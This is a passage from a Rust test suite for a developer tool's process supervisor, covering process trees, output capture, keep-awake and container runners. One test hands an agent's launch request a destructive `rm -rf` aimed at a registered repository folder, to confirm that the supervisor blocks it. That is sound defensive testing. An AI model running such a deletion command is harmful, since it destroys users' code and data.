//! Owned process trees, the process supervisor and native keep-awake, with trivial OS commands
//! (shell sleeps; `cmd`/`ping` on Windows) on the real SQLite store. Every wait is bounded; no
//! inference.
//!
//! Every test that spawns a process lives in this binary and runs serialized: a child spawned
//! while another test thread holds open files can transiently inherit them (observed with the
//! data-root lock), so spawning tests never share a test process with concurrent store reopens.
#![allow(dead_code, clippy::result_large_err)]
use devworks_adapters::containers::NativeRegistryAuth;
use devworks_adapters::fs::NativeFilesystem;
use devworks_adapters::fs::artifacts::NativeArtifactFiles;
use devworks_adapters::fs::sources::HostArtifactSources;
use devworks_adapters::power::NativePower;
use devworks_adapters::process::NativeProcessHost;
use devworks_adapters::storage::sqlite::{SqliteConfig, SqliteStore};
use devworks_core::authority::HostAuthority;
use devworks_core::authority::destructive::ProtectedRoots;
use devworks_core::authority::service as auth;
use devworks_core::context::{HostIngress, InvocationContext, PrincipalKind};
use devworks_core::gateway::Gateway;
use devworks_core::locks::LockExt;
use devworks_core::ports::Authorization;
use devworks_core::ports::process::{Probe, ProcessHost, ProcessSpec, ProcessTree, TreeStatus};
#[cfg(unix)]
use devworks_core::ports::secrets::{Secret, SecretKey, SecretStore, SessionSecrets};
use devworks_core::ports::storage::*;
use devworks_core::protocol::records::{LeaseRecord, LeaseState, SettingAssignment};
use devworks_core::protocol::results::{
    DomainCommandReply, DomainDecision, DomainQueryReply, OperationResult,
};
use devworks_core::protocol::support::Page;
use devworks_core::protocol::{
    ActorId, CommandReply, Counter, DomainFault, Id, ProjectId, Revision, RootId,
};
use devworks_core::services::UseCases;
use devworks_core::services::artifacts::ArtifactService;
use devworks_core::services::artifacts::observed::Observed;
use devworks_core::services::containers::registry_auth::WorkloadEnvironment;
use devworks_core::services::containers::runner::ContainerRunner;
use devworks_core::services::containers::service::ContainerService;
use devworks_core::services::containers::{
    backend::{Backend as ContainerBackend, CreatePlan, ownership_labels, ownership_matches},
    execution::bound_spec,
    inspection::{parse as parse_container_inspect, verified_lifecycle_target},
    probe::{self as container_probe, Availability as ContainerAvailability, HostPlatform},
};
use devworks_core::services::effect::EffectOutcome as ContainerEffectOutcome;
#[cfg(unix)]
use devworks_core::services::process::tools::RegisteredCredential;
use devworks_core::services::process::tools::{RegisteredExecutable, ToolBindings};
use devworks_core::services::process::{
    ConfirmRefusal, LaunchPolicy, LaunchRefusal, LaunchRequest, LeaseClaim, OwnedProcess,
    ProcessScope, ProcessSupervisor, STOPPED_ON_REQUEST, StopFailure, StopOutcome, StopScope,
    all_recorded,
};
use devworks_core::services::resources::{
    DispatchFailure, DispatchRefusal, MachineResource, ReconcileCause, ResourceService,
    register_machine,
};
use devworks_core::settings::catalog::{AgentRole, descriptor};
use devworks_core::settings::model;
use serde_json::{Value, json};
use std::path::PathBuf;

/// The image the native container engine tests pull and run: Alpine 3.24, pinned by its
/// multi-platform index digest. No tag: Podman refuses a reference with both a tag and a digest.
const QUALIFIED_IMAGE: &str = "docker.io/library/alpine@sha256:f59abe656b692d901e184be3445e084786602108599d2a51d229c0f5a48c71bf";
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex, MutexGuard};
use std::time::{Duration, Instant};

use devworks_test_support::{T0, TempRoot, TestClock, TestIds};

/// Serializes the tests of this binary (see the module documentation).
fn serial() -> MutexGuard<'static, ()> {
    static SERIAL: Mutex<()> = Mutex::new(());
    SERIAL.locked()
}

/// A temporary data root reopened across simulated process restarts.
struct Harness {
    root: PathBuf,
    _root: TempRoot,
    clock: Arc<TestClock>,
    ids: Arc<TestIds>,
}
impl Harness {
    fn new() -> Self {
        let guard = TempRoot::new("devworks-process-test");
        Self {
            root: guard.path().to_path_buf(),
            _root: guard,
            clock: Arc::new(TestClock::new(T0)),
            ids: Arc::new(TestIds::new()),
        }
    }
    fn store(&self) -> SqliteStore {
        SqliteStore::open(SqliteConfig::new(
            self.root.clone(),
            self.clock.clone(),
            self.ids.clone(),
            ActorId(Id::new("host").unwrap()),
        ))
        .expect("open store")
    }
    fn set_now(&self, ms: i64) {
        self.clock.0.store(ms, Ordering::SeqCst);
    }
    fn connection(&self) -> rusqlite::Connection {
        let c = rusqlite::Connection::open(self.root.join("workspace.sqlite")).unwrap();
        c.busy_timeout(Duration::from_secs(5)).unwrap();
        c
    }
    /// Seeds rows the adapter has no port for yet (projects, work items, repositories).
    fn sql(&self, batch: &str) {
        self.connection().execute_batch(batch).unwrap();
    }
    fn sql_with(&self, statement: &str, value: &str) {
        self.connection()
            .execute(statement, rusqlite::params![value])
            .unwrap();
    }
}
/// A removed-on-drop scratch directory.
struct Scratch(TempRoot);
impl Scratch {
    fn new(tag: &str) -> Self {
        Self(TempRoot::new(&format!("devworks-process-{tag}")).created())
    }
    fn path(&self, rel: &str) -> String {
        self.0.text(rel)
    }
}

/// `script` run by the platform shell.
fn shell(script: &str) -> ProcessSpec {
    let argv: Vec<String> = if cfg!(windows) {
        vec!["cmd".into(), "/C".into(), script.into()]
    } else {
        vec!["/bin/sh".into(), "-c".into(), script.into()]
    };
    ProcessSpec::new(&argv).unwrap()
}
/// A tree of a root and a descendant that each sleep for about `secs` seconds (on Windows a
/// `cmd` root waiting on its `ping` child, passed as plain words so no shell quoting applies).
fn sleeping_tree(secs: u32) -> ProcessSpec {
    if cfg!(windows) {
        let argv: Vec<String> = ["cmd", "/C", "ping", "-n", &secs.to_string(), "127.0.0.1"]
            .iter()
            .map(|s| (*s).to_owned())
            .collect();
        ProcessSpec::new(&argv).unwrap()
    } else {
        shell(&format!("sleep {secs} & sleep {secs}; wait"))
    }
}

fn id(s: &str) -> Id {
    Id::new(s).unwrap()
}
fn actor(s: &str) -> ActorId {
    ActorId(id(s))
}
fn project(s: &str) -> ProjectId {
    ProjectId(id(s))
}
fn root(s: &str) -> RootId {
    RootId(id(s))
}

struct Fx {
    h: Harness,
    store: Arc<SqliteStore>,
    svc: Arc<ResourceService>,
    cases: UseCases,
    n: Arc<AtomicU64>,
}

impl Fx {
    fn new() -> Self {
        let fx = Self::open(Harness::new(), Arc::new(AtomicU64::new(0)));
        {
            use devworks_test_support::seed::{ProjectSeed, WorkSeed};
            devworks_test_support::seed::rows(
                &*fx.store,
                &[
                    ProjectSeed::new("project-a").name("A"),
                    ProjectSeed::new("project-b").name("B"),
                ],
                &[
                    WorkSeed::feature("root-a", "project-a").title("Feature A"),
                    WorkSeed::feature("root-b", "project-b").title("Feature B"),
                ],
            )
            .unwrap();
        }
        fx.write(|tx| {
            for (a, k) in [
                ("user-a", PrincipalKind::Human),
                ("agent-a", PrincipalKind::Agent),
                ("agent-c", PrincipalKind::Agent),
                ("agent-b", PrincipalKind::Agent),
            ] {
                tx.actors().register(&actor(a), k, a)?;
            }
            Ok(())
        });
        let user = fx.ctx("user-a", PrincipalKind::Human, None);
        for (who, p) in [
            ("agent-a", "project-a"),
            ("agent-c", "project-a"),
            ("agent-b", "project-b"),
        ] {
            let by = user.clone();
            let binding = NewPrincipalBinding {
                actor: actor(who),
                kind: PrincipalKind::Agent,
                role: Some(AgentRole::Worker),
                project_id: Some(project(p)),
                tool_families: None,
                bound_by: actor("user-a"),
            };
            fx.write(move |tx| {
                auth::bind_principal(tx, &by, binding, None)
                    .map_err(|e| StorageError::InvalidRecord(format!("{e:?}")))
            });
        }
        fx
    }
    fn open(h: Harness, n: Arc<AtomicU64>) -> Self {
        let store = Arc::new(h.store());
        let svc = Arc::new(ResourceService::new(h.ids.clone(), h.clock.clone()));
        let cases = UseCases::new().with_resources(svc.clone());
        Self {
            h,
            store,
            svc,
            cases,
            n,
        }
    }
    /// A process restart: every handle is dropped, then the store is reopened (a new boot).
    fn restart(self) -> Self {
        let Fx {
            h,
            store,
            svc,
            cases,
            n,
        } = self;
        drop((cases, svc, store));
        Self::open(h, n)
    }
    fn ctx(&self, who: &str, kind: PrincipalKind, p: Option<&str>) -> InvocationContext {
        let info = self.store.info();
        HostIngress::new(&*self.store)
            .context(
                actor(who),
                kind,
                id("invocation-1"),
                id("ui-main"),
                Counter::new(info.restore_epoch).unwrap(),
                Revision::new(1).unwrap(),
            )
            .with_lineage(p.map(project), None, None)
    }
    /// An agent of `p` working on that project's root in `session`.
    fn agent(&self, who: &str, p: &str, session: &str) -> InvocationContext {
        let r = if p == "project-a" { "root-a" } else { "root-b" };
        self.ctx(who, PrincipalKind::Agent, Some(p))
            .with_lineage(Some(project(p)), Some(root(r)), None)
            .with_session(id(session))
    }
    fn write<T: Send + 'static>(
        &self,
        f: impl FnOnce(&mut dyn WriteTransaction) -> Result<T, StorageError> + Send + 'static,
    ) -> T {
        run_write(&*self.store, WriteOptions::fixture(), f).expect("write")
    }
    fn read<T>(&self, f: impl FnOnce(&dyn ReadSnapshot) -> Result<T, StorageError>) -> T {
        read_snapshot(&*self.store, &ReadOptions::default(), f).expect("read")
    }
    fn authority(&self) -> HostAuthority<'_> {
        HostAuthority {
            store: &*self.store,
            clock: &*self.h.clock,
            protected_branches: &[],
        }
    }
    fn command_keyed(
        &self,
        ctx: &InvocationContext,
        op: &str,
        key: &str,
        mut body: Value,
        revision: Option<u32>,
    ) -> DomainCommandReply {
        body["kind"] = json!(op);
        let mut frame =
            json!({"mode": "Command", "protocol": "1.0-draft.1", "requestKey": key, "body": body});
        if let Some(r) = revision {
            frame["schemaRevision"] = json!(r);
        }
        let authority = self.authority();
        let gateway = Gateway {
            authority: &authority,
            store: &*self.store,
            ids: &*self.h.ids,
        };
        self.cases
            .command(&gateway, ctx, op, frame.to_string().as_bytes())
            .expect("addressable")
    }
    fn command(&self, ctx: &InvocationContext, op: &str, body: Value) -> DomainCommandReply {
        let key = format!("key-{}", self.n.fetch_add(1, Ordering::SeqCst));
        self.command_keyed(ctx, op, &key, body, Some(2))
    }
    fn query_at(
        &self,
        ctx: &InvocationContext,
        op: &str,
        mut body: Value,
        revision: Option<u32>,
    ) -> DomainQueryReply {
        body["kind"] = json!(op);
        let mut frame =
            json!({"mode": "Query", "protocol": "1.0-draft.1", "queryId": "q-1", "body": body});
        if let Some(r) = revision {
            frame["schemaRevision"] = json!(r);
        }
        let authority = self.authority();
        let gateway = Gateway {
            authority: &authority,
            store: &*self.store,
            ids: &*self.h.ids,
        };
        self.cases
            .query(&gateway, ctx, op, frame.to_string().as_bytes())
            .expect("addressable")
    }
    fn acquire(&self, ctx: &InvocationContext, resource: &str, extra: Value) -> DomainCommandReply {
        let mut body = json!({"resourceId": resource, "expectedRevision": "1", "units": 1,
            "leaseMs": "60000"});
        for (k, v) in extra.as_object().unwrap() {
            body[k] = v.clone();
        }
        self.command(ctx, "resources.acquire", body)
    }
    fn holders(&self, ctx: &InvocationContext, resource: &str) -> Page<LeaseRecord> {
        match result(self.query_at(
            ctx,
            "resources.holders",
            json!({"resourceId": resource, "page": {"limit": 50}}),
            Some(2),
        )) {
            OperationResult::ResourcesHolders { value } => value,
            other => panic!("{other:?}"),
        }
    }
    fn waiters(
        &self,
        ctx: &InvocationContext,
        resource: &str,
        limit: u32,
        cursor: Option<&str>,
    ) -> Page<LeaseRecord> {
        let mut page = json!({"limit": limit});
        if let Some(c) = cursor {
            page["cursor"] = json!(c);
        }
        match result(self.query_at(
            ctx,
            "resources.waiters",
            json!({"resourceId": resource, "page": page}),
            Some(2),
        )) {
            OperationResult::ResourcesWaiters { value } => value,
            other => panic!("{other:?}"),
        }
    }
    fn stored(&self, lease: &LeaseRecord) -> StoredLease {
        let l = lease.id.clone();
        self.read(move |r| r.resources().lease(&l)).unwrap()
    }
    fn register(&self, def: MachineResource) -> StoredResource {
        self.write(move |tx| register_machine(tx, &def))
    }
    fn reconcile(
        &self,
        cause: ReconcileCause,
    ) -> devworks_core::services::resources::ReconcileReport {
        let svc = self.svc.clone();
        self.write(move |tx| svc.reconcile(tx, cause))
    }
    fn dispatch(
        &self,
        ctx: &InvocationContext,
        resource: &str,
        lease: &LeaseRecord,
        fence: i64,
    ) -> Result<devworks_core::services::resources::DispatchTicket, DispatchFailure> {
        let (svc, ctx, resource, lease) = (
            self.svc.clone(),
            ctx.clone(),
            resource.to_owned(),
            lease.id.clone(),
        );
        self.write(move |tx| Ok(svc.authorize_dispatch(tx, &ctx, &resource, &lease, fence)))
    }
    fn events(&self, kind: &str) -> Vec<EventRecord> {
        let mut out = Vec::new();
        let mut after = 0;
        loop {
            let page = self.read(move |r| r.history().page(&EventFilter::All, after, 500));
            out.extend(page.events.into_iter().filter(|e| e.kind == kind));
            if !page.has_more {
                return out;
            }
            after = page.next_after;
        }
    }
    fn supervisor(&self) -> ProcessSupervisor {
        ProcessSupervisor::new(
            self.store.clone(),
            Arc::new(NativeProcessHost),
            self.svc.clone(),
        )
    }
}

fn recorded(reply: DomainCommandReply) -> (DomainDecision, bool) {
    match reply {
        CommandReply::Recorded {
            receipt, replayed, ..
        } => (receipt.decision, replayed),
        other => panic!("expected a recorded decision, got {other:?}"),
    }
}
fn lease(reply: DomainCommandReply) -> LeaseRecord {
    match recorded(reply).0 {
        DomainDecision::Applied { result } | DomainDecision::NoChange { result } => match result {
            OperationResult::ResourcesAcquire { value }
            | OperationResult::ResourcesRenew { value }
            | OperationResult::ResourcesRelease { value } => value,
            other => panic!("{other:?}"),
        },
        other => panic!("expected an applied decision, got {other:?}"),
    }
}
fn unchanged(reply: DomainCommandReply) -> LeaseRecord {
    match recorded(reply).0 {
        DomainDecision::NoChange {
            result:
                OperationResult::ResourcesAcquire { value }
                | OperationResult::ResourcesRelease { value },
        } => value,
        other => panic!("expected NoChange, got {other:?}"),
    }
}
fn refused(reply: DomainCommandReply) -> DomainFault {
    match recorded(reply).0 {
        DomainDecision::Refused { fault } => fault,
        other => panic!("expected a refusal, got {other:?}"),
    }
}
fn result(reply: DomainQueryReply) -> OperationResult {
    match reply {
        DomainQueryReply::Result { result, .. } => result,
        other => panic!("expected a result, got {other:?}"),
    }
}
fn fault(reply: DomainQueryReply) -> DomainFault {
    match reply {
        DomainQueryReply::Rejected { fault, .. } => fault,
        other => panic!("expected a fault, got {other:?}"),
    }
}
fn st(l: &LeaseRecord) -> &'static str {
    match l.state {
        LeaseState::Waiting => "Waiting",
        LeaseState::Held => "Held",
        LeaseState::Releasing => "Releasing",
        LeaseState::Uncertain => "Uncertain",
        LeaseState::Released => "Released",
    }
}
fn fence(l: &LeaseRecord) -> i64 {
    l.fence.get()
}
fn release(fx: &Fx, ctx: &InvocationContext, l: &LeaseRecord, f: i64) -> DomainCommandReply {
    fx.command(
        ctx,
        "resources.release",
        json!({"leaseId": l.id.as_str(), "expectedFence": f.to_string()}),
    )
}

// ---------------------------------------------------------------------------------------------
// The native process host

fn until_empty(tree: &mut dyn ProcessTree, bound: Duration) -> Option<TreeStatus> {
    let start = Instant::now();
    while start.elapsed() < bound {
        let s = tree.poll().unwrap();
        if s.empty {
            return Some(s);
        }
        std::thread::sleep(Duration::from_millis(10));
    }
    None
}

#[test]
fn a_tree_that_finishes_reports_its_exit_code() {
    let _serial = serial();
    let mut tree = NativeProcessHost.spawn(&shell("exit 3")).unwrap();
    let status = until_empty(&mut *tree, Duration::from_secs(10)).expect("finished");
    assert_eq!(status.exit_code, Some(3));
    assert!(!tree.identity().birth.is_empty());
}

/// The private control channel (DW-047's DevTools pipe): what the host writes reaches the
/// child's read end, what the child writes comes back, and the channel ends with the child.
/// On Windows the inherited handle values are named on the command line (here read by
/// PowerShell's anonymous pipe client, as Chromium's `--remote-debugging-io-pipes` reads them).
#[test]
fn a_control_pipe_is_a_private_channel_to_the_child() {
    let _serial = serial();
    let mut spec = if cfg!(windows) {
        let script = "& { param($i, $o); $in = New-Object System.IO.Pipes.AnonymousPipeClientStream([System.IO.Pipes.PipeDirection]::In, [string]$i); $out = New-Object System.IO.Pipes.AnonymousPipeClientStream([System.IO.Pipes.PipeDirection]::Out, [string]$o); $line = (New-Object System.IO.StreamReader($in)).ReadLine(); $b = [System.Text.Encoding]::ASCII.GetBytes('got ' + $line); $out.Write($b, 0, $b.Length); $out.Flush(); $out.Dispose() }";
        ProcessSpec::new(&[
            "powershell".into(),
            "-NoProfile".into(),
            "-NonInteractive".into(),
            "-Command".into(),
            script.into(),
        ])
        .unwrap()
    } else {
        shell("IFS= read -r line <&3; printf 'got %s' \"$line\" >&4")
    };
    spec.control_pipe = Some(devworks_core::ports::process::ControlPipe {
        windows_args: vec!["{read}".into(), "{write}".into()],
    });
    let mut tree = NativeProcessHost.spawn(&spec).unwrap();
    let (mut to_child, mut from_child) = tree.take_control().expect("a control channel");
    assert!(tree.take_control().is_none(), "handed out once");
    std::io::Write::write_all(&mut to_child, b"hello\n").unwrap();
    std::io::Write::flush(&mut to_child).unwrap();
    let mut reply = String::new();
    std::io::Read::read_to_string(&mut from_child, &mut reply).unwrap();
    assert_eq!(reply, "got hello");
    let status = until_empty(&mut *tree, Duration::from_secs(30)).expect("finished");
    assert_eq!(status.exit_code, Some(0));
    // A child without a control pipe gets none.
    let mut plain = NativeProcessHost.spawn(&shell("exit 0")).unwrap();
    assert!(plain.take_control().is_none());
    until_empty(&mut *plain, Duration::from_secs(10)).expect("finished");
}

#[test]
fn the_forced_stop_reaps_every_descendant() {
    let _serial = serial();
    #[cfg(unix)]
    {
        // The descendant writes its pid, so its end is checked independently of the group.
        let dir = std::env::temp_dir().join(format!("devworks-tree-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("child.pid");
        let script = format!("sleep 30 & echo $! > '{}'; sleep 30; wait", file.display());
        let mut tree = NativeProcessHost.spawn(&shell(&script)).unwrap();
        let start = Instant::now();
        let child: libc::pid_t = loop {
            if let Some(pid) = std::fs::read_to_string(&file)
                .ok()
                .and_then(|s| s.trim().parse().ok())
            {
                break pid;
            }
            assert!(start.elapsed() < Duration::from_secs(10), "no child pid");
            std::thread::sleep(Duration::from_millis(10));
        };
        assert!(!tree.poll().unwrap().empty);
        tree.kill().unwrap();
        let status = until_empty(&mut *tree, Duration::from_secs(5)).expect("tree emptied");
        assert_eq!(status.exit_code, None, "killed by a signal");
        // The descendant is gone too (collected by init once it died).
        let start = Instant::now();
        loop {
            // SAFETY: a signal-0 existence check. A zombie awaiting its reaper is dead too
            // (containers without an init that reaps keep zombies).
            let zombie = std::fs::read_to_string(format!("/proc/{child}/stat"))
                .ok()
                .and_then(|s| {
                    s.rsplit_once(')')
                        .map(|(_, rest)| rest.trim_start().starts_with('Z'))
                })
                .unwrap_or(false);
            let alive = unsafe { libc::kill(child, 0) } == 0 && !zombie;
            if !alive {
                break;
            }
            assert!(
                start.elapsed() < Duration::from_secs(5),
                "descendant survived"
            );
            std::thread::sleep(Duration::from_millis(10));
        }
        // Once empty, the group is never signalled again.
        tree.kill().unwrap();
        let _ = std::fs::remove_dir_all(&dir);
    }
    #[cfg(windows)]
    {
        let mut tree = NativeProcessHost.spawn(&sleeping_tree(30)).unwrap();
        // The tree sleeps 30 s: its job is not empty until it is killed.
        assert!(!tree.poll().unwrap().empty);
        tree.kill().unwrap();
        until_empty(&mut *tree, Duration::from_secs(5)).expect("job emptied");
        assert_eq!(NativeProcessHost.probe(tree.identity()), Probe::Gone);
    }
}

#[cfg(unix)]
#[test]
fn a_cooperative_stop_lets_the_tree_exit_on_its_own() {
    let _serial = serial();
    let mut tree = NativeProcessHost
        .spawn(&shell("trap 'exit 0' TERM; while :; do sleep 0.05; done"))
        .unwrap();
    std::thread::sleep(Duration::from_millis(200));
    assert!(tree.request_stop().unwrap());
    let status = until_empty(&mut *tree, Duration::from_secs(5)).expect("stopped");
    assert_eq!(status.exit_code, Some(0));
}

#[test]
fn an_orphaned_tree_is_verified_by_birth_and_terminated() {
    let _serial = serial();
    let tree = NativeProcessHost.spawn(&sleeping_tree(30)).unwrap();
    let identity = tree.identity().clone();
    // A crash: the owner disappears without stopping the tree.
    std::mem::forget(tree);
    // Nothing stops a forgotten tree; it sleeps 30 s.
    assert_eq!(NativeProcessHost.probe(&identity), Probe::Alive);
    // A reused pid (different birth) is never treated as the recorded process.
    let mut other = identity.clone();
    other.birth = different_birth(&identity.birth);
    other.group = None;
    assert_eq!(NativeProcessHost.probe(&other), Probe::Gone);
    assert_eq!(NativeProcessHost.terminate(&other), Probe::Gone);
    assert_eq!(
        NativeProcessHost.probe(&identity),
        Probe::Alive,
        "untouched"
    );
    let after = NativeProcessHost.terminate(&identity);
    assert_eq!(after, Probe::Gone, "{after:?}");
}

#[test]
fn a_missing_program_starts_nothing() {
    let _serial = serial();
    let spec = ProcessSpec::new(&["devworks-no-such-program-xyz".to_owned()]).unwrap();
    assert!(matches!(
        NativeProcessHost.spawn(&spec),
        Err(devworks_core::ports::process::ProcessError::Spawn(_))
    ));
}

#[test]
fn dropping_an_owned_tree_kills_it() {
    let _serial = serial();
    let tree = NativeProcessHost.spawn(&sleeping_tree(30)).unwrap();
    let identity = tree.identity().clone();
    std::thread::sleep(Duration::from_millis(100));
    drop(tree);
    let start = Instant::now();
    while NativeProcessHost.probe(&identity) == Probe::Alive {
        assert!(
            start.elapsed() < Duration::from_secs(5),
            "tree survived its owner"
        );
        std::thread::sleep(Duration::from_millis(10));
    }
}

#[test]
fn captured_output_is_readable() {
    let _serial = serial();
    let mut spec = shell("echo devworks-output");
    spec.capture_output = true;
    let mut tree = NativeProcessHost.spawn(&spec).unwrap();
    let (mut out, _err) = tree.take_output().expect("pipes");
    let mut text = String::new();
    std::io::Read::read_to_string(&mut out, &mut text).unwrap();
    assert!(text.contains("devworks-output"), "{text}");
    until_empty(&mut *tree, Duration::from_secs(10)).expect("finished");
    assert!(tree.take_output().is_none(), "taken once");
}

#[test]
fn native_merged_capture_preserves_stdout_stderr_write_order() {
    let _serial = serial();
    let mut spec = shell(if cfg!(windows) {
        "echo first & echo second 1>&2 & echo third"
    } else {
        "printf 'first\\n'; printf 'second\\n' >&2; printf 'third\\n'"
    });
    spec.capture_output = true;
    spec.merge_output = true;
    let mut tree = NativeProcessHost.spawn(&spec).unwrap();
    let (mut output, mut empty) = tree.take_output().expect("merged output pipe");
    let mut bytes = Vec::new();
    std::io::Read::read_to_end(&mut output, &mut bytes).unwrap();
    let mut stderr = Vec::new();
    std::io::Read::read_to_end(&mut empty, &mut stderr).unwrap();
    let status = until_empty(&mut *tree, Duration::from_secs(10)).expect("finished");
    assert_eq!(status.exit_code, Some(0));
    assert!(stderr.is_empty());
    let text = String::from_utf8_lossy(&bytes);
    assert!(text.find("first").unwrap() < text.find("second").unwrap());
    assert!(text.find("second").unwrap() < text.find("third").unwrap());
}

#[test]
fn keep_awake_holds_a_native_request_and_releases_it() {
    let _serial = serial();
    use devworks_core::ports::process::{PowerPort, PowerRequest};
    match NativePower.prevent_idle_sleep() {
        Ok(mut held) => {
            assert!(matches!(held.status(), PowerRequest::Effective { .. }));
            drop(held);
        }
        // Without a power facility (for example no logind on a Linux runner) the request is
        // reported unavailable with a reason, never as effective.
        Err(reason) => {
            assert!(!reason.is_empty());
            let linux = cfg!(all(unix, not(target_os = "macos")));
            assert!(
                linux,
                "macOS and Windows always offer the request: {reason}"
            );
        }
    }
}

// ---------------------------------------------------------------------------------------------
// The process supervisor

fn policy_parts() -> (NativeFilesystem, ProtectedRoots) {
    (
        NativeFilesystem::default(),
        ProtectedRoots::new(vec![], vec![], None),
    )
}

/// Holds a real native child after spawn, before the supervisor can register it.
struct DelayedRegistrationHost {
    spawned: std::sync::mpsc::Sender<()>,
    resume: Mutex<std::sync::mpsc::Receiver<()>>,
}
impl ProcessHost for DelayedRegistrationHost {
    fn platform(&self) -> &'static str {
        NativeProcessHost.platform()
    }
    fn environment(&self) -> Vec<(String, String)> {
        NativeProcessHost.environment()
    }
    fn spawn(
        &self,
        spec: &ProcessSpec,
    ) -> Result<Box<dyn ProcessTree>, devworks_core::ports::process::ProcessError> {
        let tree = NativeProcessHost.spawn(spec)?;
        self.spawned.send(()).expect("test receiver");
        self.resume
            .lock()
            .unwrap()
            .recv_timeout(Duration::from_secs(15))
            .expect("resume registration");
        Ok(tree)
    }
    fn probe(&self, identity: &devworks_core::ports::process::NativeIdentity) -> Probe {
        NativeProcessHost.probe(identity)
    }
    fn terminate(&self, identity: &devworks_core::ports::process::NativeIdentity) -> Probe {
        NativeProcessHost.terminate(identity)
    }
}

// The roots a host composes at boot name only its data and skill folders. Every launch (process
// tools, watchers, containers, MCP servers, packages) is checked against the repositories
// registered now, so an agent's command cannot remove a registered repository's folder
// (DW-327).
#[cfg(unix)]
#[test]
fn a_launch_is_checked_against_the_repositories_registered_now() {
    let _serial = serial();
    let fx = Fx::new();
    let repo = fx.h.root.with_extension("checkout");
    std::fs::create_dir_all(repo.join(".git")).unwrap();
    let location = repo.display().to_string();
    fx.h.sql_with(
        "INSERT INTO repositories(id,canonical_location,revision) VALUES('repo-a',?1,1)",
        &location,
    );
    let (fs, boot_roots) = policy_parts();
    let policy = LaunchPolicy {
        fs: &fs,
        roots: &boot_roots,
        protected_branches: &[],
    };
    let spec = ProcessSpec::new(&["rm".to_owned(), "-rf".to_owned(), location]).unwrap();
    let verdict = fx.supervisor().preflight(&spec, &policy);
    assert!(
        matches!(
            verdict,
            devworks_core::authority::shell::CommandVerdict::Blocked { .. }
        ),
        "{verdict:?}"
    );
    let refused = fx.supervisor().launch(
        &fx.agent("agent-a", "project-a", "s-a"),
        LaunchRequest {
            spec,
            operation_id: None,
            lease: None,
            approved_hold: false,
        },
        &policy,
    );
    assert!(matches!(refused, Err(LaunchRefusal::Blocked(_))));
    assert!(repo.join(".git").exists());
    let _ = std::fs::remove_dir_all(&repo);
}

#[test]
fn container_cli_runner_uses_owned_process_and_redacts_bounded_native_output() {
    let _serial = serial();
    let fx = Fx::new();
    let runner = ContainerRunner::new(
        Arc::new(fx.supervisor()),
        Arc::new(NativeFilesystem::default()),
        ProtectedRoots::new(Vec::new(), Vec::new(), None),
    );
    let mut spec = shell("echo private-token");
    spec.capture_output = true;
    let result = runner
        .run(
            &fx.agent("agent-a", "project-a", "s-a"),
            None,
            spec,
            Duration::from_secs(10),
            1024,
            &["private-token".into()],
        )
        .unwrap();
    assert_eq!(result.exit_code, Some(0));
    assert!(
        !result
            .stdout
            .windows(b"private-token".len())
            .any(|x| x == b"private-token")
    );
    assert!(result.stderr.is_empty());
    assert!(!result.truncated);
    assert_eq!(fx.events("ProcessReaped").len(), 1);
}

#[cfg(unix)]
#[test]
fn container_cli_runner_allows_subsecond_execution_before_cleanup() {
    let _serial = serial();
    let fx = Fx::new();
    let runner = ContainerRunner::new(
        Arc::new(fx.supervisor()),
        Arc::new(NativeFilesystem::default()),
        ProtectedRoots::new(Vec::new(), Vec::new(), None),
    );
    let mut spec = shell("sleep 0.1; echo ready");
    spec.capture_output = true;
    let result = runner
        .run(
            &fx.agent("agent-a", "project-a", "s-a"),
            None,
            spec,
            Duration::from_millis(950),
            1024,
            &[],
        )
        .unwrap();
    assert_eq!(result.exit_code, Some(0));
    assert_eq!(result.stdout, b"ready\n");
}

#[test]
#[ignore = "requires a separately supplied running Docker engine"]
fn native_docker_probe_uses_registered_executable_and_owned_processes() {
    let _serial = serial();
    let fx = Fx::new();
    let path = std::env::var_os("DEVWORKS_TEST_DOCKER_PATH")
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from("/usr/local/bin/docker"));
    let bindings = ToolBindings::new(
        [RegisteredExecutable {
            id: id("docker"),
            path,
        }],
        std::iter::empty(),
    )
    .unwrap();
    let runner = ContainerRunner::new(
        Arc::new(fx.supervisor()),
        Arc::new(NativeFilesystem::default()),
        ProtectedRoots::new(Vec::new(), Vec::new(), None),
    );
    let outcome = container_probe::probe(
        &runner,
        &bindings,
        &fx.agent("agent-a", "project-a", "s-a"),
        ContainerBackend::Docker,
        HostPlatform {
            os: std::env::consts::OS,
            arch: std::env::consts::ARCH,
            macos_major: 0,
        },
    );
    assert_eq!(
        outcome.availability,
        ContainerAvailability::Healthy,
        "{outcome:?}"
    );
    assert!(outcome.version.unwrap().contains("Docker version"));
    assert_eq!(fx.events("ProcessReaped").len(), 2);
}

#[test]
#[ignore = "requires a separately supplied Docker engine; pulls QUALIFIED_IMAGE"]
fn native_docker_owned_lifecycle_uses_the_exact_planned_container() {
    let _serial = serial();
    let fx = Fx::new();
    let path = std::env::var_os("DEVWORKS_TEST_DOCKER_PATH")
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from("/usr/local/bin/docker"));
    // Pulled first: the create below is bounded at 10 s, which a pull may take on its own.
    let pulled = std::process::Command::new(&path)
        .args(["pull", QUALIFIED_IMAGE])
        .output()
        .unwrap();
    assert!(
        pulled.status.success(),
        "{}",
        String::from_utf8_lossy(&pulled.stderr)
    );
    let bindings = ToolBindings::new(
        [RegisteredExecutable {
            id: id("docker"),
            path: path.clone(),
        }],
        std::iter::empty(),
    )
    .unwrap();
    let runner = ContainerRunner::new(
        Arc::new(fx.supervisor()),
        Arc::new(NativeFilesystem::default()),
        ProtectedRoots::new(Vec::new(), Vec::new(), None),
    );
    let context = fx.agent("agent-a", "project-a", "s-a");
    let name = format!("dw-native-test-{}", std::process::id());
    struct Cleanup {
        path: PathBuf,
        name: String,
    }
    impl Drop for Cleanup {
        fn drop(&mut self) {
            let _ = std::process::Command::new(&self.path)
                .args(["rm", "-f", &self.name])
                .output();
        }
    }
    let _cleanup = Cleanup {
        path,
        name: name.clone(),
    };
    let backend = ContainerBackend::Docker;
    let run = |args| {
        let spec = bound_spec(&bindings, backend, args, None).unwrap();
        let result = runner
            .run(&context, None, spec, Duration::from_secs(10), 16_384, &[])
            .unwrap();
        assert_eq!(
            result.exit_code,
            Some(0),
            "{}",
            String::from_utf8_lossy(&result.stderr)
        );
        result
    };
    let labels = ownership_labels("operation-a", "project-a", "Agent");
    let command = ["sleep".to_owned(), "30".to_owned()];
